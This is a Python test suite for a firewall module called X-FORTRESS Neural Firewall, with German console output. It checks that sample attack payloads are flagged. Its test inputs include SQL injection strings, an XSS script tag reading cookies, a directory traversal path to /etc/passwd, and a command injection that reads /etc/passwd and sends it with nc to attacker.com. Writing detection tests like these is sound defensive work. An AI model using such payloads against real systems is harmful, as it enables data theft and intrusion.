# tests/test_firewall.py
"""
X-FORTRESS Neural Firewall Tests
Powered by XsiKOM DIGITAL PROJECTS
"""

import sys, os
sys.path.insert(0, os.path.dirname(os.path.dirname(__file__)))

from core.neural_firewall import (
    NeuralFirewall, NetworkEvent,
    ThreatLevel, AttackType
)


def make_event(ip="192.168.1.1", payload="", path="/", port=80):
    return NetworkEvent(
        source_ip=ip, destination_ip="10.0.0.1",
        port=port, protocol="HTTP",
        payload=payload, path=path,
        size_bytes=len(payload)
    )


def test_safe_traffic():
    print("\n🧪 Test 1: Normaler Traffic → SAFE")
    fw = NeuralFirewall()
    a  = fw.analyze_event(make_event(payload="Hello World"))
    assert a.threat_level == ThreatLevel.SAFE
    print(f"   ✅ Ergebnis: {a.threat_level.name}")


def test_sql_injection():
    print("\n🧪 Test 2: SQL Injection → erkannt")
    fw = NeuralFirewall()
    a  = fw.analyze_event(make_event(
        payload="' OR 1=1; DROP TABLE users; --"
    ))
    assert a.threat_level.value >= ThreatLevel.MEDIUM.value
    assert a.attack_type == AttackType.SQL_INJECTION
    print(f"   ✅ Erkannt: {a.attack_type.value} | {a.threat_level.name}")


def test_xss_attack():
    print("\n🧪 Test 3: XSS Angriff → erkannt")
    fw = NeuralFirewall()
    a  = fw.analyze_event(make_event(
        payload="<script>document.cookie</script>"
    ))
    assert a.threat_level.value >= ThreatLevel.MEDIUM.value
    assert a.attack_type == AttackType.XSS
    print(f"   ✅ Erkannt: {a.attack_type.value} | {a.threat_level.name}")


def test_command_injection():
    print("\n🧪 Test 4: Command Injection → erkannt")
    fw = NeuralFirewall()
    a  = fw.analyze_event(make_event(
        payload="; cat /etc/passwd | nc attacker.com 4444"
    ))
    assert a.threat_level.value >= ThreatLevel.MEDIUM.value
    print(f"   ✅ Erkannt: {a.attack_type.value} | {a.threat_level.name}")


def test_directory_traversal():
    print("\n🧪 Test 5: Directory Traversal → erkannt")
    fw = NeuralFirewall()
    a  = fw.analyze_event(make_event(
        path="/../../../etc/passwd"
    ))
    assert a.threat_level.value >= ThreatLevel.LOW.value
    print(f"   ✅ Erkannt: {a.attack_type.value} | {a.threat_level.name}")


def test_ip_blocking():
    print("\n🧪 Test 6: IP Blocking")
    fw = NeuralFirewall()
    fw.block_ip("1.2.3.4")
    a  = fw.analyze_event(make_event(ip="1.2.3.4"))
    assert a.threat_level == ThreatLevel.CRITICAL
    print(f"   ✅ Blockierte IP erkannt: {a.threat_level.name}")


def test_response_time():
    print("\n🧪 Test 7: Reaktionszeit < 50ms")
    fw = NeuralFirewall()
    a  = fw.analyze_event(make_event(
        payload="' OR 1=1 UNION SELECT * FROM users--"
    ))
    assert a.response_time_ms < 50.0
    print(f"   ✅ Reaktionszeit: {a.response_time_ms:.3f}ms")


def test_whitelist():
    print("\n🧪 Test 8: Whitelist")
    fw = NeuralFirewall()
    fw.whitelist_ip("192.168.1.1")
    assert "192.168.1.1" in fw.whitelisted_ips
    print(f"   ✅ IP erfolgreich whitelistet")


def run_all_tests():
    print("=" * 60)
    print("🧪 X-FORTRESS NEURAL FIREWALL TESTS")
    print("   Powered by XsiKOM DIGITAL PROJECTS")
    print("=" * 60)

    tests = [
        test_safe_traffic,
        test_sql_injection,
        test_xss_attack,
        test_command_injection,
        test_directory_traversal,
        test_ip_blocking,
        test_response_time,
        test_whitelist,
    ]

    passed = failed = 0
    for t in tests:
        try:
            t()
            passed += 1
        except AssertionError as e:
            print(f"   ❌ FEHLGESCHLAGEN: {e}")
            failed += 1
        except Exception as e:
            print(f"   ❌ FEHLER: {e}")
            failed += 1

    print("\n" + "=" * 60)
    print(f"   Ergebnis: {passed}/{len(tests)} Tests bestanden")
    print("   ✅ ALLE TESTS BESTANDEN!" if not failed else f"   ❌ {failed} Tests fehlgeschlagen!")
    print("=" * 60)
    return failed == 0


if __name__ == "__main__":
    sys.exit(0 if run_all_tests() else 1)